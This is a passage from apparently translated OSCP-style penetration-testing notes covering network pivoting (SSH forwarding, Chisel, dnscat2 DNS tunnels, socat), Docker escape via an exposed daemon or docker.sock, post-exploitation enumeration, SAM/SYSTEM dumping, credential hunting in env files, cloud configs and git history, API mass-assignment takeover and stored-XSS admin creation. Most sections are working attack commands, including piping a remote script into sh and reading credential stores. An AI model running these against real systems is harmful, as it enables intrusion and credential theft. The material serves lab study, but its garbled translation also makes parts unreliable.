**🎯 When used:** **Nothing** is open! Only DNS works (UDP port 53).

| Step | Where to run it?     | What order do you give?                           | Why (simple)                                                   |
| ---- | ------------------ | --------------------------------------- | ------------------------------------------------------------- |
| 1    | Kali (DNS Server)    | `sudo dnsmasq -C dnsmasq.conf -d`       | "Start a DNS server for your domain"                       |
| 2    | Kali               | `dnscat2-server feline.corp`            | "Turn on the dnscat2 server for the feline.corp domain"              |
| 3    | Hacked car       | `./dnscat feline.corp`                  | "Run the dnscat2 client to connect to the server through DNS"      |
| 4    | Cali (in dnscat2) | `windows`                               | "See how many sessions you have"                                    |
| 5    | Cali (in dnscat2) | `window -i 1`                           | "Enter session number 1"                                     |
| 6    | Cali (in dnscat2) | `listen 127.0.0.1:4455 10.10.10.11:445` | "Open port 4455 to connect to internal SMB through DNS" |
| 7    | Kali               | `smbclient -p 4455 -L //127.0.0.1/`     | "Connect to Kali itself to reach the internal fileshare through the DNS tunnel!"   |

---

## 9.10 Quick checklist table

| If this were the case | Go to |
|------------------|----------|
| You have Socat on Linux | **Socat** |
| You have SSH and you want to see a specific port | **SSH -L** |
| You have SSH and you want to see the entire internal network | **SSH -D + Proxychains** |
| The firewall does not allow bind, but you have SSH outbound | **SSH -R** |
| Want to be VPN-like without the hassle of proxychains? | **sshuttle** |
| It is Windows and has OpenSSH | **ssh.exe** |
| It is Windows and does not have OpenSSH | **Plink** |
| Windows and admin | **Netsh** |
| You only have HTTP (web) span/DPI | **Chisel** |
| Only DNS works | **dnscat2** |

Put this cheat sheet next to the terminal and go step by step while practicing! 🎯





## 9.11 First part: diagnosis commands (I know what's going on!)

You run these commands on **the machine you hacked** (eg CONFLUENCE01 or PGDATABASE01):

| Command                        | It's like you're asking        | If so, what answer did you see?                                                                    |
| ------------------------------ | -------------------------- | ------------------------------------------------------------------------------------ |
| `ip addr`                      | "How many network cards do you have?"   | You can see how many IPs it has (for example, one WAN and one LAN)                               |
| `ip route`                     | "What networks do you watch?" | You can see what the internal network is (for example 10.4.50.0)                                             |
| `ping 10.10.10.10` (Kali IP) | "Are you hooking up with Callie?"       | **arrived =** you have a way out <br> **didn't arrive =** the firewall is in front of you                        |
| `nc -zv 10.10.10.10 22`      | "SSH port to Kali open?"   | **Open =** You can do SSH reverse <br> **Closed =** SSH is blocked                          |
| `nc -zv 10.10.10.10 80`      | "HTTP port open to Kali?"  | **Open =** You can hit Chisel <br> **Closed =** HTTP is also blocked                           |
| `nslookup google.com`          | "Does DNS work?"          | **Worked =** You can hit dnscat2<br> **Didn't work =** You have nothing!                     |
| `which ssh`                    | "Do you have an SSH client?"         | **Yes =** You can use SSH tunnel <br> **No =** Go to Socat or Chisel |
| `which socat`                  | "Do you have Socat?"              | **Had =** Quickly forward a port <br> **Had not =** You have to take a tool                    |

---

## 9.12 Part II: Decision table (if this was → go for it!)

```
┌─────────────────────────────────────────────────────────────  ┐
│ 1. Can you directly SSH into Kali?                            │
│     (nc -zv 10.10.10.10 22)                                   │
└─────────────────────────────────────────────────────────────  ┘
        │
   ┌────┴────                                                   ┐
  yes no
   │                                                            │
   ▼         ▼
┌────────┐  ┌──────────────────────────────────────────────     ┐
│ Method 1 │ │ 2. Can Kali SSH into you?                        │
│ SSH │ │ (means you have an SSH server?)                       │
│ Remote │  └──────────────────────────────────────────────     ┘
│        │                                                      │
│Port/Dyn│    ┌────┴────                                        ┐
│Forward │ Yes No
│(19.3.3)│    │                                                 │
│(19.3.4)│    ▼         ▼
└────────┐  ┌────────┐  ┌──────────────────────────────────     ┐
         │ │ Method 2 │ │ 3. Is HTTP open to Kali?              │
         │  │ SSH    │  │    (nc -zv 10.10.10.10 80)            │
         │  │ Local  │  └──────────────────────────────────     ┘
         │  │Port/Dyn│                                          │
         │  │Forward │    ┌────┴────                            ┐
         │ │(19.3.1)│ Yes No
         │  │(19.3.2)│    │                                     │
         └───────────┘    ▼         ▼
                         ┌────────┐  ┌────────────────────────── ┐
                         │ Method 3 │ │ 4. Does DNS work?       │
                         │ Chisel │  │    (nslookup)            │
                         │ HTTP   │  └────────────────────────── ┘
                         │Tunnel  │                             │
                         │(20.1.2)│    ┌────┴────               ┐
                         └────────┘ Yes No
                                       │                        │
                                       ▼         ▼
                                    ┌────────┐  ┌──────────     ┐
                                    │ Method 4 │ │ Man!         │
                                    │dnscat2 │ │ Nothing        │
                                    │ You don't have DNS │ │!   │
                                    │Tunnel  │  │               │
                                    │(20.2.2)│  │               │
                                    └────────┘  └──────────     ┘
```

---



### 9.12.1 Mode 1: SSH works from Target to Kali → SSH Remote Port Forward

**Simple story:** Target can "call" Kali. So Target calls and says "Open a port on Kali so I can send the data".

| Stage | Where to run it? | Order | Simple reason (how) |
|:-----:|----------------|-------|-------------------|
| 1 | **Kali** | `sudo systemctl start ssh` | Prepare Kali to SSH |
| 2 | **Target** | `python3 -c 'import pty; pty.spawn("/bin/bash")'` | Clean the shell so you can SSH |
| 3 | **Target** | `ssh -N -R 127.0.0.1:2345:10.4.50.215:5432 kali@10.10.10.10` | Tell Kali: "Open port 2345 on yourself to reach my internal database" |
| 4 | **Kali** | `ss -ntplu` | See if port 2345 is open or not |
| 5 | **Kali** | `psql -h 127.0.0.1 -p 2345 -U postgres` | Go and connect to the database from the same port 2345! |

**Note:** `-R` means **Reverse** (on the contrary). Target connects to Kali, but the port opens on Kali!

---

### 9.12.2 Mode 2: Kali can SSH to Target → SSH Local Port Forward

**Simple story:** Kali can connect to Target. So Kali says "Open a port on the Target so I can connect to the database remotely".

| Stage | Where to run it? | Order | Simple reason (how) |
|:-----:|----------------|-------|-------------------|
| 1 | **Target** | `ssh database_admin@10.4.50.215` | First, go to see the internal network |
| 2 | **Target** | `for i in $(seq 1 254); do nc -zv -w 1 172.16.50.$i 445; done` | Look to see if it has port 445 (SMB) in the internal network. |
| 3 | **Target** | `ssh -N -L 0.0.0.0:4455:172.16.50.217:445 database_admin@10.4.50.215` | Tell the internal server: "Open port 4455 on my WAN to 172.16.50.217:445" |
| 4 | **Kali** | `smbclient -p 4455 -L //10.10.10.10/ -U hr_admin --password=Welcome1234` | Go connect to that port 4455 remotely and get the file! |

**Note:** `-L` means **Local**. The port on the first machine (Target) is opened so that Kali can connect.

---

### 9.12.3 Mode 3: HTTP open but SSH closed → Chisel HTTP Tunnel

**Simple story:** Only "web" works. So we use a tool that looks like a "web page" but is actually building a tunnel!

| Stage | Where to run it? | Order | Simple reason (how) |
|:-----:|----------------|-------|-------------------|
| 1 | **Kali** | `sudo cp $(which chisel) /var/www/html/` | Put the Chisel tool on the web server so that Target can download it |
| 2 | **Kali** | `sudo systemctl start apache2` | Turn on the web server so that Target can download |
| 3 | **Target** | `wget 10.10.10.10/chisel -O /tmp/chisel && chmod +x /tmp/chisel` | Go and download Kali Chisel from the web server |
| 4 | **Kali** | `chisel server --port 8080 --reverse` | Make Kali the "listening station" on port 8080 |
| 5 | **Target** | `/tmp/chisel client 10.10.10.10:8080 R:socks` | Target say to Callie: "Let's connect, make SOCKS on Callie that I can walk through." |
| 6 | **Kali** | `ss -ntplu` | See if Jorak (port 1080) is built on Kali or not |
| 7 | **Kali** | `sudo apt install ncat` | Installing a tool that can use SSH in Jorak |
| 8 | **Kali** | `ssh -o ProxyCommand='ncat --proxy-type socks5 --proxy 127.0.0.1:1080 %h %p' database_admin@10.4.50.215` | Now do SSH, but say "Go through that tunnel of mine to get to the database!" |

**Note:** `R:socks` means Jorak is made on the **server** (Kali), not on the client!

---

### 9.12.4 Mode 4: Only DNS works → dnscat2 DNS Tunnel

**Simple story:** You have nothing! No SSH, no HTTP. You can only "ask site name" (DNS Query). So you put the data in the name of the site!

| Stage | Where to run it? | Order | Simple reason (how) |
|:-----:|----------------|-------|-------------------|
| 1 | **Kali** (in the name of FELINEAUTHORITY) | `sudo tcpdump -i ens192 udp port 53` | Listen and see who is asking you for DNS |
| 2 | **Kali** | `dnscat2-server feline.corp` | Say "I am the DNS server for the domain feline.corp" and wait |
| 3 | **Target** | `cd ~/dnscat` | Go to the folder where the dnscat2 tool is |
| 4 | **Target** | `./dnscat feline.corp` | Target starts asking DNS from Kali and creates a secret tunnel |
| 5 | **Kali** (inside dnscat2) | `windows` | See how many windows/clients you have |
| 6 | **Kali** (inside dnscat2) | `window -i 1` | Go to window number 1 (Target). |
| 7 | **Kali** (inside dnscat2) | `listen 127.0.0.1:4455 10.10.10.11:445` | Say: "Open port 4455 on the phone to reach HRSHARES port 445" |
| 8 | **Kali** | `smbclient -p 4455 -L //127.0.0.1 -U hr_admin --password=Welcome1234` | Now connect to the internal file server from the same port 4455! |

**Note:** Target puts whatever it wants to say in **domain name** (for example `salam.feline.corp`) and Kali answers in **TXT Record**!

---

### 9.12.5 Additional mode: You have less tools → Socat Port Forward

**Simple story:** Target has no tools. But you found something called Socat. With it you make a "bridge" between two ports.

| Stage | Where to run it? | Order | Simple reason (how) |
|:-----:|----------------|-------|-------------------|
| 1 | **Target** | `socat TCP-LISTEN:2345,fork TCP:10.4.50.215:5432` | Tell Target: "Anyone who connects to your port 2345, send it to the internal database (port 5432)." |
| 2 | **Kali** | `psql -h 10.10.10.10 -p 2345 -U postgres` | Now connect directly to port 2345 Target and it will be as if you are connecting to the database! |

**Note:** `fork` means "several people can connect at the same time".

---

## 9.13 Quick Cheat Sheet

| If it was like that                                                   | What does it mean?                         | Go to               | Golden key              |
| ----------------------------------------------------------------- | ------------------------------- | ---------------------- | ----------------------- |
| `nc -zv kali 22` said **open**                                     | Target can SSH into Kali | **SSH Remote Forward** | `-R`                    |
| `nc -zv kali 22` said **failed** but `nc -zv kali 80` said **open** | Only HTTP works             | **Chisel**             | `--reverse` + `R:socks` |
| `nslookup` worked but no TCP open                           | You only have DNS                    | **dnscat2**            | `feline.corp`           |
| It had `which ssh` and Kali can connect                            | You have two-way SSH                | **SSH Local Forward**  | `-L`                    |
| It had `which socat`                                                | You have a simple tool                | **Socat**              | `TCP-LISTEN`            |





## 9.14 Pivot from inside the container (Docker Network)

```bash
# 1. Network Identification — The container is its own localhost, not the host
hostname -I
ip a
ip route
cat /etc/hosts
```

| Address | Meaning |
|---|---|
| `172.17.x.x` | Docker's default bridge |
| `172.18.x.x` – `172.30.x.x` | Docker custom networking |
| `10.x.x.x` | Normal network or overlay |
| `fd00::` | IPv6 ULA |

```bash
# 2. Scan neighbors without nmap (when the tool is not installed)
python3 -c "
import socket
from concurrent.futures import ThreadPoolExecutor
def check(t):
    ip, port = t
    s = socket.socket(); s.settimeout(0.3)
    try:
        if s.connect_ex((ip, port)) == 0: print(f'OPEN {ip}:{port}')
    finally: s.close()
base='172.18.0.'
ports=[22,80,443,2375,3000,5000,5432,6379,8000,8080,9000,15672,27017]
tasks=[(f'{base}{i}',p) for i in range(1,255) for p in ports]
with ThreadPoolExecutor(max_workers=200) as ex: list(ex.map(check,tasks))
"
```

```bash
# 3. If you have nmap
nmap -sn 172.18.0.0/24
nmap -sT -Pn -p22,80,443,2375,3000,5432,6379,8080,15672,27017 172.18.0.0/24
```

| Port | Service | Test |
|---|---|---|
| `2375/2376` | Docker daemon without TLS | `curl http://$IP:2375/version` → host root |
| `5432` | PostgreSQL | `psql -h $IP -U postgres` |
| `6379` | Redis | `redis-cli -h $IP` |
| `15672` | RabbitMQ Management | UI with credentials |
| `27017` | MongoDB | `mongosh $IP:27017` |
| `9200` | Elasticsearch | `curl $IP:9200/_cat/indices` |
| `9000` | Portainer/MinIO | admin or S3 |
| `3000` | Gitea/Gitness/Grafana | Code and token repositories |

```bash
# 4. Open Docker daemon — full host control
docker -H tcp://$IP:2375 ps
docker -H tcp://$IP:2375 images
docker -H tcp://$IP:2375 run -v /:/host --rm -it alpine chroot /host /bin/bash

# 5. docker.sock inside the container
ls -la /var/run/docker.sock
docker -H unix:///var/run/docker.sock ps
docker -H unix:///var/run/docker.sock run -v /:/mnt --rm -it alpine chroot /mnt sh

# 6. Transfer tool to container without internet
# On Kali: python3 -m http.server 80
# Inside the container: curl -s http://$LHOST/linpeas.sh | sh
```

```bash
# 7. If you have CAP_NET_ADMIN — tunnel to internal network
ip addr add 172.18.0.250/24 dev eth0 2>/dev/null
socat TCP-LISTEN:9001,fork,reuseaddr TCP:172.18.0.6:15672
```

**Note:** Inside the container, `127.0.0.1` is the same container; The host services are located on the gateway IP (`ip route | grep default`). Test the gateway before scanning.

| Sign | Meaning |
|---|---|
| `CapEff: 0000003fffffffff` | Almost privileged → simple escape |
| `/proc/1/cgroup` includes `docker` | You are inside the container |
| `.dockerenv` in root | Docker container |
| `KUBERNETES_SERVICE_HOST` | Inside the Pod |


# 10. Post-Exploitation, Loot and Collecting

## 10.1 Linux

```bash
# 1. Identity and network
id; whoami; hostname; uname -a
ip a; arp -a; cat /etc/hosts

# 2. Users
cat /etc/passwd; ls -la /home/

# 3. sudo
sudo -l; sudo -V

# 4. SUID
find / -perm -u=s -type f 2>/dev/null

# 5. capabilities
getcap -r / 2>/dev/null

# 6. cron
cat /etc/crontab; ls -la /etc/cron.*; pspy64

# 7. Interesting files
find / -name "*flag*" 2>/dev/null
find / -name "id_rsa" 2>/dev/null
find / -name ".bash_history" 2>/dev/null

# 8. config
cat /var/www/html/*/wp-config.php 2>/dev/null

# 9. processes
ps aux; netstat -tulpn
```

```bash
# Quick check of important groups
id | grep -E "disk|docker|lxd|adm|sudo"

# Polkit version
pkexec --version

# root scripts in home
find /home -name "*.py" -exec ls -la {} \;

# Shell scripts with root owner
find / -name "*.sh" -user root 2>/dev/null

# The final implementation of linPEAS
./linpeas.sh
```

## 10.2 Windows

```cmd
:: 1. identity
whoami; whoami /priv; whoami /groups
systeminfo; hostname; net user

:: 2. Network
ipconfig /all; arp -a; route print; netstat -ano

:: 3. Services
wmic service get name,displayname,pathname,startmode

:: 4. Scheduled Tasks
schtasks /query /fo LIST /v

:: 5. Registry with password
reg query HKLM /f password /t REG_SZ /s
reg query HKCU /f password /t REG_SZ /s

:: 6. Interesting files
dir /s /b C:\Users\*\*flag*.txt
findstr /si "password" C:\Users\*\*.txt

:: 7. SAM/SYSTEM
reg save HKLM\SAM c:\temp\sam.hiv
reg save HKLM\SYSTEM c:\temp\sys.hiv

:: 8. Ports
netstat -ano
```

```cmd
:: 9. Mandatory Level
whoami /groups | findstr "Mandatory"

:: 10. Exact OS version
systeminfo | findstr /B /C:"OS Name" /C:"OS Version"

:: 11. Patches
wmic qfe get Caption,Description,HotFixID,InstalledOn

:: 12. Local admins
net localgroup administrators

:: 13. Filtered Scheduled Tasks
schtasks /query /fo LIST /v | findstr /i "TaskName\|Run As"

:: 14. winPEAS
Invoke-winPEAS >> .out

:: 15. Autologon
reg query HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon
```

---


## 10.3 Credential Hunting

```bash
# 1. Home directories and environment files
ls -la /root /home/* 2>/dev/null
find / -name ".env" -o -name "*.env" -o -name "*.env.*" 2>/dev/null | grep -v proc

# 2. Content search (fast and targeted)
grep -rIl -E "password|passwd|secret|token|api[_-]?key" /etc /opt /app /home /var/www 2>/dev/null | head -30

# 3. Main process environment (often includes service keys)
tr '\0' '\n' < /proc/1/environ
cat /proc/*/environ 2>/dev/null | tr '\0' '\n' | grep -iE "pass|secret|key|token"

# 4. History of Shell and tools
cat ~/.bash_history ~/.zsh_history ~/.mysql_history ~/.psql_history 2>/dev/null
grep -iE "pass|mysql|ssh|curl -u" ~/.bash_history 2>/dev/null | head -20

# 5. SSH keys and cloud configurations
find / -name "id_rsa" -o -name "id_ed25519" -o -name "authorized_keys" 2>/dev/null
cat ~/.aws/credentials ~/.docker/config.json ~/.kube/config ~/.netrc 2>/dev/null

# 6. Files without suspicious extension (token/note)
ls -la /root /home/* /opt /srv 2>/dev/null | grep -vE '\.(sh|py|conf|log|txt|service)$'
```

| File | What does it have |
|---|---|
| `/root/<name without suffix>` | Token, admin note, password |
| `/app/.env` | DATABASE_URL, SECRET_KEY, service key |
| `/etc/hosts`, `/etc/resolv.conf` | Internal network map and DNS |
| `~/.aws/credentials` | IAM keys |
| `~/.docker/config.json` | Registry authentication |
| `~/.git-credentials` | Repository token |
| `/var/lib/mysql/`, `*.sql` | Database dump |

```bash
# Search for hashes and passwords in web configuration files
grep -rE "DB_PASS|MYSQL_PWD|SECRET_KEY|JWT_SECRET|RABBITMQ|REDIS" /var/www /opt /app 2>/dev/null | head -20
```

**Rule:** Each file containing a token or password is the key to enter the **next service**. Immediately register it in the list of credentials with the source and test it on open services.

## 10.4 Git History Mining

```bash
# 1. Access to the repository
git clone http://user:pass@$IP:3000/space/repo.git
git clone http://oauth2:$TOKEN@$IP:3000/space/repo.git          # GitLab/Gitea/Gitness
git clone ssh://git@$IP:2222/space/repo.git

# If UI is just SPA, get archive from API
curl -s "http://$IP:3000/api/v1/repos/<space>/<repo>/archive/main.zip" \
  -H "Authorization: Bearer $TOKEN" -o repo.zip && unzip -q repo.zip

# 2. Complete history (all branches)
git log --all --oneline
git log --all --stat
git log -p --all | head -200
git branch -a && git tag

# 3. Deleted Files — The Original Treasure
git log --all --diff-filter=D --name-only --pretty=format:"%H %s"
git log --all --full-history -- .env
git show $(git log --all --full-history --format=%H -- .env | head -1):.env

# 4. Search all blobs for the sensitive file name
git rev-list --all | while read c; do
  git ls-tree -r "$c" --name-only | grep -E '\.env|secret|credential|config'
done | sort -u

# 5. Search for content in the entire history
git log -p --all | grep -iE "password|secret|token|api[_-]?key|BEGIN.*PRIVATE|SECRET_KEY"

# 6. Automatic tool
gitleaks detect --source . --verbose --report-format json --report-path leaks.json
trufflehog git file://. --only-verified
```

| Found | Meaning | After that |
|---|---|---|
| `REFRESH_TOKEN=eyJ...` | Token sat down | Hit the API with it |
| `JWT_SECRET_KEY=...` | Signature key | Forge JWT for admin |
| `AWS_ACCESS_KEY_ID=...` | cloud key | `aws sts get-caller-identity` |
| `DATABASE_URL=...` | Database connection | `psql` / `mysql` |
| `BEGIN RSA PRIVATE KEY` | Private key | SSH/TLS |
| `RABBITMQ_USER/PASSWORD` | message queue | MQ Management (Chapter 12) |

```bash
# If the repository is not available, use the .git dump on the web
git-dumper http://$IP/.git/ ./repo_dump
cd repo_dump && git log --all --oneline
```

**NOTE:** Even if the file `.env` is removed from the master branch, it remains in old commits. `--full-history` and `--diff-filter=D` are two switches that have the highest efficiency.


# 11. Web Deep Dive — From XSS to Deserialization

## 11.1 Introduction to Web Application Attacks

### 11.1.1 Web Application Assessment Methodology

**Scenario:** Explaining the concepts of web application penetration testing (White-box, Black-box, Gray-box) and introducing OWASP Top 10

| Order | Explanation | Where does it run? |
|-------|-------|----------------|
| *No special order - theoretical concepts* | Explanation of testing methods: White-box (full access to the source code), Black-box (no information), Gray-box (limited information) | - |

---



#### 11.1.1.1 Fingerprinting Web Servers with Nmap

**Scenario:** Detecting Apache web server version on target 10.10.10.10 and discovering interesting directories

| Order | Explanation | Where does it run? |
|-------|-------|----------------|
| `sudo nmap -p80 -sV 10.10.10.10` | Scan port 80 to identify the service and web server version (Apache httpd 2.4.41) | Kali Linux |
| `sudo nmap -p80 --script=http-enum 10.10.10.10` | Scan with http-enum script to detect sensitive directories like /login.php, /db/, /uploads/ | Kali Linux |

---

#### 11.1.1.2 Technology Stack Identification with Wappalyzer

**Scenario:** Using the Wappalyzer online service to identify the technology stack of the megacorpone.com website.

| Order | Explanation | Where does it run? |
|-------|-------|----------------|
| *No command - use Wappalyzer website* | Passive analysis of megacorpone.com to identify OS, UI framework, web server, JavaScript libraries | Browser (Kali Firefox) |

---

#### 11.1.1.3 Directory Brute Force with Gobuster

**Scenario:** brute force hidden directories and files on 10.10.10.10 web server

| Order | Explanation | Where does it run? |
|-------|-------|----------------|
| `gobuster dir -u 10.10.10.10 -w /usr/share/wordlists/dirb/common.txt -t 5` | brute force directories with wordlist common.txt and 5 threads to reduce traffic | Kali Linux |

---

#### 11.1.1.4 Security Testing with Burp Suite

**Scenario:** Setup Burp Suite and configure Firefox to intercept HTTP/HTTPS traffic

| Order | Explanation | Where does it run? |
|-------|-------|----------------|
| `burpsuite` | Run Burp Suite Community Edition from Terminal | Kali Linux |
| *Firefox configuration:* `about:preferences#general` → Network Settings → Manual proxy: `127.0.0.1:8080` | Set Firefox to use Burp Proxy on port 8080 | Firefox on Kali |
| `cat /etc/hosts` (and add `10.10.10.10 offsecwp`) | Setting the offsecwp hostname to access the VM | Kali Linux |
| `cat /usr/share/wordlists/rockyou.txt \| head` | Display the first 10 passwords from rockyou.txt for brute force | Kali Linux |

**Additional Note:** Burp Suite has Proxy (intercept), Repeater (repeat requests), and Intruder (automated attacks) tools. Intruder with payload list is used for brute force attack on WordPress login.

---



#### 11.1.1.5 Debugging Page Content

**Scenario:** Using Firefox Developer Tools to check source code and find hidden information in offsecwp

| Order | Explanation | Where does it run? |
|-------|-------|----------------|
| *Firefox Developer Tools:* `F12` or `Ctrl+Shift+K` (Web Console) | Open Developer Tools to inspect JavaScript, HTML source, and inspect element | Firefox on Kali |
| *Pretty Print Source:* `{}` button in Debugger | Reformatting minified code for better readability | Firefox Developer Tools |
| *Inspector:* right click on element → Inspect | Checking HTML elements and hidden form fields | Firefox Developer Tools |

---

#### 11.1.1.6 Inspecting HTTP Response Headers and Sitemaps

**Scenario:** Checking HTTP headers and checking robots.txt to discover hidden paths

| Order | Explanation | Where does it run? |
|-------|-------|----------------|
| `curl https://www.google.com/robots.txt` | Download robots.txt file to see disallow/allow paths | Kali Linux |
| *Firefox Network Tool:* `F12` → Network tab → Refresh page | View requests and response headers including Server header | Firefox Developer Tools |

---

#### 11.1.1.7 Enumerating and Abusing APIs

**Scenario:** Discovery and exploitation of vulnerable REST API on 10.10.10.10:5001/5002 for privilege escalation

| Command                                                                                                                                                                                                                                                                                                           | Explanation                                                                   | Where does it run? |
| ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ----------------------------------------------------------------------- | --------------- |
| `gobuster dir -u http://10.10.10.10:5002 -w /usr/share/wordlists/dirb/big.txt -p pattern`                                                                                                                                                                                                                       | brute force API endpoints with pattern file to discover /books/v1, /users/v1 | Kali Linux      |
| `curl -i http://10.10.10.10:5002/users/v1`                                                                                                                                                                                                                                                                      | Get list of users from API (including admin)                                 | Kali Linux      |
| `gobuster dir -u http://10.10.10.10:5002/users/v1/admin/ -w /usr/share/wordlists/dirb/small.txt`                                                                                                                                                                                                                | brute force admin subdirectories to discover /password                         | Kali Linux      |
| `curl -i http://10.10.10.10:5002/users/v1/admin/password`                                                                                                                                                                                                                                                       | Endpoint/password check (405 METHOD NOT ALLOWED)                       | Kali Linux      |
| `curl -i http://10.10.10.10:5002/users/v1/login`                                                                                                                                                                                                                                                                | Checking endpoint login (404 NOT FOUND)                                    | Kali Linux      |
| `curl -d '{"password":"fake","username":"admin"}' -H 'Content-Type: application/json' http://10.10.10.10:5002/users/v1/login`                                                                                                                                                                                   | Login test with POST and JSON payload                                        | Kali Linux      |
| `curl -d '{"password":"lab","username":"offsecadmin"}' -H 'Content-Type: application/json' http://10.10.10.10:5002/users/v1/register`                                                                                                                                                                           | Trying to register a new user (fail: email required)                     | Kali Linux      |
| `curl -d '{"password":"lab","username":"corp","email":"pwn@corp.com","admin":"True"}' -H 'Content-Type: application/json' http://10.10.10.10:5002/users/v1/register`                                                                                                                                        | Register with admin=True for privilege escalation                         | Kali Linux      |
| `curl -d '{"password":"lab","username":"corp"}' -H 'Content-Type: application/json' http://10.10.10.10:5002/users/v1/login`                                                                                                                                                                                   | Login and receive JWT token                                                | Kali Linux      |
| `curl 'http://10.10.10.10:5002/users/v1/admin/password' -H 'Content-Type: application/json' -H 'Authorization: OAuth eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJleHAiOjE2NDkyNzEyMDEsImlhdCI6MTY0OTI3MDkwMSwic3ViIjoib2Zmc2VjIn0.MYbSaiBkYpUGOTH-tw6ltzW0jNABCDACR3_FdYLRkew' -d '{"password": "pwned"}'`          | Trying to change admin password with POST (405 error)                              | Kali Linux      |
| `curl -X 'PUT' 'http://10.10.10.10:5002/users/v1/admin/password' -H 'Content-Type: application/json' -H 'Authorization: OAuth eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJleHAiOjE2NDkyNzE3OTQsImlhdCI6MTY0OTI3MTQ5NCwic3ViIjoib2Zmc2VjIn0.OeZH1rEcrZ5F0QqLb8IHbJI7f9KaRAkrywoaRUAsgA4' -d '{"password": "pwned"}'` | Changing admin password with PUT (successful)                                         | Kali Linux      |
| `curl -d '{"password":"pwned","username":"admin"}' -H 'Content-Type: application/json' http://10.10.10.10:5002/users/v1/login`                                                                                                                                                                                  | Login test with the new admin password                                           | Kali Linux      |
| `curl --proxy 127.0.0.1:8080 ...`                                                                                                                                                                                                                                                                                 | Send request to Burp Proxy for review                                  | Kali Linux      |

**Additional Note:** The API has a Mass Assignment vulnerability that allows registration with admin=True. With JWT token, admin password can be changed with PUT.

---

## 11.2 Cross-Site Scripting

### 11.2.1 Stored vs Reflected XSS Theory

**Scenario:** Explaining the theory of types of XSS (Stored, Reflected, DOM-based)

| Order | Explanation | Where does it run? |
|-------|-------|----------------|
| *without instructions - theoretical concepts* | Description of Stored XSS (stored in database), Reflected XSS (in URL/link), DOM-based XSS (change of DOM) | - |

---

### 11.2.2 JavaScript Refresher

**Scenario:** A quick review of JavaScript to better understand XSS attacks

| Command                        | Explanation                                | Where does it run?         |
| ------------------------------ | ------------------------------------ | ----------------------- |
| *JavaScript code in Console:*    | Simple function test in Firefox Console | Firefox Developer Tools |
| ```javascript                  | Definition of the function of multiplying two numbers            | Firefox Console         |
| function multiplyValues(x,y) { |                                      |                         |
| return x * y;                  |                                      |                         |
| }                              |                                      |                         |
| let a = multiplyValues(3, 5)   |                                      |                         |
| console.log(a)                 |                                      |                         |
| ```                            |                                      |                         |

---

### 11.2.3 Identifying XSS Vulnerabilities

**Scenario:** Identification of entry points for XSS with special characters test

| Command                       | Explanation                                | Where does it run?          |
| ----------------------------- | ------------------------------------ | ------------------------ |
| *Manual test:* `< > ' " { } ;` | Special characters for sanitization test | In the input fields of the website |

---

### 11.2.4 Basic XSS

**Scenario:** Stored XSS exploit in WordPress Visitors plugin on offsecwp

| Command                                                                                 | Explanation                                   | Where does it run?     |
| --------------------------------------------------------------------------------------- | --------------------------------------- | ------------------- |
| *In Burp Repeater:* User-Agent: `<script>alert(42)</script>`                            | XSS payload injection in the User-Agent header  | Burp Suite Repeater |
| *login to WordPress:* `http://offsecwp/wp-login.php` (admin/password)                      | Login to the admin console to test the payload | Firefox on Kali     |
| *Access to:* `http://offsecwp/wp-admin/admin.php?page=visitors-app%2Fadmin%2Fstart.php` | See pop-up alert(42) Confirmation of XSS       | Firefox on Kali     |

---

### 11.2.5 Privilege Escalation via XSS

**Scenario:** Using Stored XSS to create a new admin account in WordPress

| Command                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                    | Explanation                                            | Where does it run?      |
| ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------ | ------------------------------------------------ | -------------------- |
| *JavaScript code to get the nonce:*                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                          | XMLHttpRequest to get the nonce from user-new.php | JS Compress (online) |
| ```javascript                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                              |                                                  |                      |
| var ajaxRequest = new XMLHttpRequest();                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                    |                                                  |                      |
| var requestURL = "/wp-admin/user-new.php";                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                 |                                                  |                      |
| var nonceRegex = /ser" value="([^"]*?)"/g;                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                 |                                                  |                      |
